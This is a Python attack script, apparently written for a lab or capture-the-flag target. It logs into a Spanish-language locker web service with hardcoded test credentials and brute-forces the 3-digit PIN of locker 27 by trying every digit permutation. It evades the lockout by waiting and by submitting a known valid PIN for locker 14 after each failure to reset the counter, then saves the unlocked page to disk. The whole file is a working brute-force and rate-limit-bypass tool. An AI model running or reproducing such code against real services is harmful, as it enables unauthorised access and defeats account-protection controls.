#!/usr/bin/env python3
import re, sys, time, itertools, http.client, urllib.parse as P, collections
HOST=(sys.argv[1] if len(sys.argv)>1 else "fed757272703.vpd.do").replace("https://","").strip("/")
conn=http.client.HTTPSConnection(HOST,timeout=20); cookie=""
def req(m,path,body=None):
    global cookie
    h={"User-Agent":"M"}
    if cookie:h["Cookie"]=cookie
    if body is not None:h["Content-Type"]="application/x-www-form-urlencoded"
    conn.request(m,path,body,h); r=conn.getresponse(); d=r.read().decode("utf-8","replace")
    sc=r.getheader("Set-Cookie")
    if sc:cookie=sc.split(";")[0]
    return r.status,d
def csrf(h):m=re.search(r'name="_csrf" value="([^"]+)"',h);return m.group(1) if m else None
def tag(st,h):
    if 'bloque' in h.lower() or st==423: return 'LOCK'
    if 'no cuenta' in h: return 'MALF'
    if st==200 and ('Casillero 27, abierto' in h or 'PIN correcto' in h): return 'OPEN'
    if 'no es' in h.replace('no es suyo','X'): return 'wrong'
    return f'OTHER{st}'
_,h=req("GET","/ingresar")
req("POST","/ingresar",P.urlencode({"_csrf":csrf(h),"correo":"rocio@tagua.test","clave":"la-maleta-verde-va-atras"}))
_,h=req("GET","/casilleros/27"); t27=csrf(h)
_,h=req("GET","/casilleros/14"); t14=csrf(h)
# unlock wait
for i in range(14):
    st,h=req("POST","/casilleros/27/abrir",P.urlencode({"_csrf":t27,"pin":"901"}))
    if tag(st,h)!='LOCK': print("unlocked; probe901=",tag(st,h),flush=True); break
    print("locked",i,flush=True); time.sleep(12)
cands=["".join(p) for p in itertools.permutations("0123456789",3)]
tal=collections.Counter(); t0=time.time()
for i,pin in enumerate(cands):
    st,h=req("POST","/casilleros/27/abrir",P.urlencode({"_csrf":t27,"pin":pin}))
    tg=tag(st,h); tal[tg]+=1
    if tg=='OPEN':
        g=re.search(r'Guarda ([^<\s]+)',h)
        print(f"*** OPEN pin={pin} guarda={g.group(1) if g else '?'} ***",flush=True)
        open("/tmp/cid98_ficha_27.html","w").write(h); break
    if tg not in ('wrong','MALF'):
        print(f"[{i}] pin={pin} tag={tg}",flush=True)
        if tg=='LOCK':
            # wait + reset
            for j in range(14):
                st2,h2=req("POST","/casilleros/27/abrir",P.urlencode({"_csrf":t27,"pin":pin}))
                if tag(st2,h2)!='LOCK': h=h2;st=st2; break
                time.sleep(12)
    # reset after each fail
    req("POST","/casilleros/14/abrir",P.urlencode({"_csrf":t14,"pin":"507"}))
    if i%120==0: print(f"[{i}] tally={dict(tal)} t={time.time()-t0:.0f}s",flush=True)
    time.sleep(0.02)
print("FINAL tally=",dict(tal),"t=",f"{time.time()-t0:.0f}s",flush=True)
